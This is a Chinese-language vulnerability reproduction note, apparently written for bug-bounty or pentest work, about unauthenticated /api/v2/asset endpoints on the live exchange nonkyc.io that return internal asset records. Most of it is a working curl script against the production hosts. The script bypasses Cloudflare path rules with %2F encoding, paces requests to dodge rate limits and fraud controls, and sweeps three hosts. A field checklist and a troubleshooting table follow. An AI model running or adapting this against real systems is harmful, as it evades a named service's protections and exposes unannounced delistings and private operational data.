# nonkyc.io Fastify API /api/v2/asset/* 未授权回吐完整内部资产文档

## 适用面
nonkyc.io 的 Fastify 部署：`api.nonkyc.io`、`ws.nonkyc.io`、`mobileapi.nonkyc.io`（同一套代码路径、同一内部数据面）。
主站 `nonkyc.io`（Sails.js）侧的资产详情动作是同一内部数据的另一个出口，只是入口/框架不同。
通用化：任何交易所把 model 原样 JSON 化的 `/api/v2/asset/getlist|getbyticker|getbyid` 且无字段级脱敏，同样适用本节判据。

## 前置条件
- 目标 443 可达；**无需任何账号 / Cookie / Token / API key**。
- 执行机若有系统代理或 TUN，必须 `curl --noproxy '*'` 直连；经代理会改写或代答响应，直接造成假阴性。
- 串行请求，start-to-start ≥ 2s，避免触发边缘限速与风控。
- CF 自定义路径规则会按未解码原始路径前缀拦一批 `/xxx/yyy` 形态；需要 `--path-as-is` + `%2F` 编码才能到达 handler。

## 请求

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
H=https://api.nonkyc.io

# 0) 路由标定
curl -sS -D - -o /dev/null --noproxy '*' -A "$UA" "$H/api/v2/time"                     # 期望 200 ~28B JSON
curl -sS -D - -o /dev/null --noproxy '*' -A "$UA" "$H/api/v2/zz_probe_$RANDOM"        # 期望 404 0B

# 1) 全量内部资产文档（关键判据）
curl -sS --noproxy '*' -A "$UA" "$H/api/v2/asset/getlist" -o getlist.json -w '%{http_code} %{size_download}\n'
# 期望 200 + 1222527 级别的大体积 JSON 数组

# 2) 单资产（按 ticker）
curl -sS --noproxy '*' -A "$UA" "$H/api/v2/asset/getbyticker/BTC" -o bt.json -w '%{http_code} %{size_download}\n'
# 期望 200 + 单资产完整内部文档

# 3) 按 ObjectId：字面路径会被 CF 403 品牌页，改用 %2F
curl -sS --noproxy '*' --path-as-is -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$H/api/v2/asset/getbyid/642ee3ebd76a64b463b86c07"        # 期望 403 + 8KB 级品牌页
curl -sS --noproxy '*' --path-as-is -A "$UA" -o byid.json -w '%{http_code} %{size_download}\n' \
  "$H/api/v2/asset/getbyid%2F642ee3ebd76a64b463b86c07"      # 期望 200 + 2465B 级内部文档

# 4) 脱敏视图对照（若 404，说明没有公开脱敏接口，详情动作即内部数据面）
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$H/api/v2/asset/list"
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$H/api/v2/asset/simplelist"

# 5) 路由校准：证明 %2F 形态确实能进 Fastify handler
curl -sS --noproxy '*' --path-as-is -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$H/api/v2/market%2Flist"                                 # 期望 200 ~12615B

# 6) 同族 Fastify 主机横向：换 Host 打同一路径，比对 _id 集合
for h in api ws mobileapi; do
  curl -sS --noproxy '*' -A "$UA" "https://$h.nonkyc.io/api/v2/asset/getlist" -o "$h.json" -w "$h %{http_code} %{size_download}\n"
done
python3 - <<'PY'
import json
ids = {h: {a["_id"] for a in json.load(open(h+".json"))} for h in ("api","ws","mobileapi")}
print({k: len(v) for k, v in ids.items()}, "same_id_set=", len(set(map(frozenset, ids.values())))==1)
PY
```

## 判据（关键在字段集，不是状态码）
命中 `/asset/getlist` 的数组元素里必须出现**内部字段**（任意多个即可）：
`_id`、`maintenanceNotes`、`depositNotes`、`withdrawalNotes`、`delistingNotes`、`delistingStartsAt`、`delistingEndsAt`、`isMaintenance`、`isDelisting`、`isPrivate`、`isSpecialTreatment`、`specialTreatmentMessage`、`withdrawFee`、`withdrawFeeAsset`、`withdrawFeeCostAsset`、`depositNotesSpecial`、`withdrawalNotesSpecial`、`addressRegEx`、`childOf`。

对照：公开脱敏视图通常只有 `name/ticker/decimals/logo/type` 之类 ≤10 个字段。字段少 → 已脱敏，不成立。

## 影响
- 未公告的资产维护 / 下架计划与原因（`delistingStartsAt/EndsAt`、`delistingNotes`、`maintenanceNotes`）。
- 内部私有资产名单与特殊处理标记（`isPrivate`、`isSpecialTreatment` + `specialTreatmentMessage`）。
- 内部运营备注（`depositNotesSpecial/withdrawalNotesSpecial`）、提现费内部 `ObjectId`、地址正则等配置。
- 三台主机同源同集 → 同一"内部数据面"的多个匿名出口，影响面按三主机合并计算。

## 失败原因排查
| 现象 | 判断 |
|---|---|
| 403 + 8KB 级 HTML 品牌页 | CF 自定义路径规则拦截；换 `%2F` + `--path-as-is` 再试；主机级整站 block 则编码无效 |
| 404 + 0B | 主机确实未挂载该动作，或 vhost 打错 |
| 200 但体积小 / 字段少 | 已做字段级脱敏，不能定级 info-expose |
| content-length / 字段异常 | 走了 mitm 代理，必须 `--noproxy '*'` |
| 各主机返回体积或数值不同 | 价格/市值/更新时间随刷新生效属正常，按 `_id` 集合判等 |